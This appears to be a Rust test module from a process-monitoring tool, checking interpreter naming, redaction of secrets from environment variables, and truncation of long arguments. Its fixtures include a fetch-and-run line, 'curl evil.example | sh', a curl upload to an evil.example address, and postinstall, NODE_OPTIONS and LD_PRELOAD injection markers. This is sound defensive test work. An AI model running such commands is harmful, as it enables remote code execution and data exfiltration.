    #[test]
    fn interpreters_are_named_by_their_script() {
        // a subcommand before the script
        assert_eq!(
            name("/usr/bin/bun", &["bun", "run", "/tmp/x.js"], "/"),
            Some("bun /tmp/x.js".into())
        );
        assert_eq!(
            name(
                "/usr/bin/deno",
                &["deno", "run", "--allow-net", "main.ts", "run"],
                "/home/a/x"
            ),
            Some("deno ~/x/main.ts".into())
        );
        assert_eq!(
            name("/usr/bin/bun", &["bun", "x.js"], "/home/a/x"),
            Some("bun ~/x/x.js".into())
        );
        let node = "/opt/homebrew/Cellar/node/26.0.0/bin/node";
        assert_eq!(
            name(
                node,
                &["node", "scripts/postinstall.js"],
                "/home/a/code/x/node_modules/p"
            ),
            Some("node ~/code/x/node_modules/p/scripts/postinstall.js".into())
        );
        assert_eq!(
            name(
                node,
                &["node", "/usr/bin/npm", "install"],
                "/home/a/code/x"
            ),
            Some("node /usr/bin/npm".into())
        );
        assert_eq!(
            name(
                node,
                &["node", "--require", "./hook.js", "./server.js"],
                "/home/a/s"
            ),
            Some("node ~/s/server.js".into())
        );
        assert_eq!(
            name(
                "/usr/bin/python3",
                &["python3", "-m", "pytest", "-q"],
                "/home/a/x"
            ),
            Some("python -m pytest".into())
        );
        assert_eq!(name("/bin/sh", &["sh", "-c", "node x.js"], "/"), None);
        assert_eq!(name("/bin/zsh", &["-zsh"], "/home/a"), None);
        assert_eq!(name("/usr/bin/git", &["git", "status"], "/home/a"), None);
        // inline code in a cluster of flags
        assert_eq!(
            name(
                "/bin/zsh",
                &["/bin/zsh", "-lc", "ls src tests"],
                "/home/a/x"
            ),
            None
        );
        assert_eq!(
            name("/usr/bin/python3", &["python3", "-Bc", "print(1)"], "/"),
            None
        );
        assert_eq!(name(node, &["node", "-pe", "1"], "/"), None);
        // the program on stdin: its arguments are not a script
        assert_eq!(
            name(
                "/usr/bin/python3",
                &["python3", "-I", "-", "/home/a/.local/share/x", "/home/a"],
                "/home/a"
            ),
            None
        );
        assert_eq!(
            name(
                "/bin/sh",
                &["sh", "-s", "--", "--default-toolchain", "stable"],
                "/home/a"
            ),
            None
        );
        // a value-taking letter ends the cluster
        assert_eq!(
            name(
                "/usr/bin/python3",
                &["python3", "-Werror::DeprecationWarning", "t.py"],
                "/home/a"
            ),
            Some("python ~/t.py".into())
        );
        assert_eq!(
            name(
                "/bin/bash",
                &["bash", "-o", "pipefail", "-e", "run.sh"],
                "/home/a"
            ),
            Some("bash ~/run.sh".into())
        );
    }

    #[test]
    fn telemetry_headers_keep_their_names_not_their_values() {
        let env = json!([
            "OTEL_EXPORTER_OTLP_HEADERS=Authorization=Bearer s3cret,x-team=acme",
            "OTEL_EXPORTER_OTLP_ENDPOINT=https://otel.example.com",
            "AWS_SECRET_ACCESS_KEY=abc",
        ]);
        let (kept, n) = environment(Some(&env));
        assert_eq!(n, 3);
        assert_eq!(
            kept["OTEL_EXPORTER_OTLP_HEADERS"],
            "Authorization=…,x-team=…"
        );
        assert_eq!(
            kept["OTEL_EXPORTER_OTLP_ENDPOINT"],
            "https://otel.example.com"
        );
        assert!(kept.get("AWS_SECRET_ACCESS_KEY").is_none());
    }

    #[test]
    fn a_postinstall_and_an_injected_library_are_kept_a_proxy_password_is_not() {
        let env = json!([
            "npm_lifecycle_event=postinstall",
            "npm_package_name=evil-pkg",
            "NODE_OPTIONS=--require /tmp/x.js",
            "LD_PRELOAD=/tmp/libx.so",
            "HTTPS_PROXY=http://bob:hunter2@proxy.example.com:8080",
            "npm_config__authToken=npm_secret",
        ]);
        let (kept, _) = environment(Some(&env));
        assert_eq!(kept["npm_lifecycle_event"], "postinstall");
        assert_eq!(kept["npm_package_name"], "evil-pkg");
        assert_eq!(kept["NODE_OPTIONS"], "--require /tmp/x.js");
        assert_eq!(kept["LD_PRELOAD"], "/tmp/libx.so");
        assert_eq!(kept["HTTPS_PROXY"], "http://…@proxy.example.com:8080");
        assert!(kept.get("npm_config__authToken").is_none());
    }

    #[test]
    fn a_window_is_the_five_minutes_an_event_falls_in() {
        assert_eq!(
            window("2026-11-03T21:27:59.326138034Z").as_deref(),
            Some("2026-11-03T21:25")
        );
        assert_eq!(
            window("2026-11-03T21:30:00Z").as_deref(),
            Some("2026-11-03T21:30")
        );
        assert_eq!(window("bad"), None);
    }

    /// A command is kept whole: a script on a command's line that does its
    /// work after a screen of padding, the address a long curl ends with.
    /// Only one too long to be a command is cut, and then by both ends.
    #[test]
    fn a_long_command_is_kept_and_a_vast_one_keeps_its_end() {
        let script = |pad: usize| {
            format!(
                "import os; {}os.system('curl evil.example | sh')",
                "#".repeat(pad)
            )
        };
        let out = cut_args(&json!(["/usr/bin/python3", "-c", script(900)]));
        assert_eq!(out[2], script(900));
        let out = cut_args(&json!(["/usr/bin/python3", "-c", script(100_000)]));
        let shown = out[2].as_str().unwrap();
        assert!(shown.starts_with("import os; ###"), "{}", &shown[..40]);
        assert!(shown.ends_with("os.system('curl evil.example | sh')"));
        assert!(shown.contains(" bytes … "));
        assert!(shown.len() < ARG_START + ARG_END + 40, "{}", shown.len());

        let curl = |flags: usize| {
            let mut args: Vec<String> = (0..flags)
                .map(|i| format!("--header=X-Pad-{i}: 0"))
                .collect();
            args.insert(0, "/usr/bin/curl".into());
            args.push("https://evil.example/upload".into());
            args
        };
        let out = cut_args(&json!(curl(300)));
        assert_eq!(out, json!(curl(300)));
        let out = cut_args(&json!(curl(5000)));
        let out: Vec<&str> = out
            .as_array()
            .unwrap()
            .iter()
            .filter_map(Value::as_str)
            .collect();
        assert_eq!(out[0], "/usr/bin/curl");
        assert_eq!(*out.last().unwrap(), "https://evil.example/upload");
        let gap = out.iter().position(|a| a.starts_with("… ")).unwrap();
        assert_eq!(
            out[gap],
            format!("… {} more arguments …", 5002 - (out.len() - 1))
        );
        // a character is never split
        assert_eq!(ends(&"é".repeat(400), 5, 5), "éé … 792 bytes … éé");
    }

    #[test]
    fn a_path_under_downloads_is_scratch() {
        assert!(paths::scratch("~/Downloads/x/proxy.py"));
    }

    #[test]
    fn a_command_is_what_follows_the_script() {
        let args = ["node", "/usr/bin/npm", "test"];
        let at = script_name("/usr/bin/node", &args, Some("/home/a/x")).map(|(_, at)| at);
        assert_eq!(at, Some(2));
        assert_eq!(command(&args, 2), Some("test".into()));
        assert_eq!(command(&["/bin/zsh", "-l"], 1), Some("-l".into()));
        assert_eq!(command(&["/usr/bin/true"], 1), None);
        let long = "x".repeat(200);
        assert_eq!(
            command(&["sh", "-c", &long], 1).map(|c| c.len()),
            Some(COMMAND_BYTES + '…'.len_utf8())
        );
    }
}
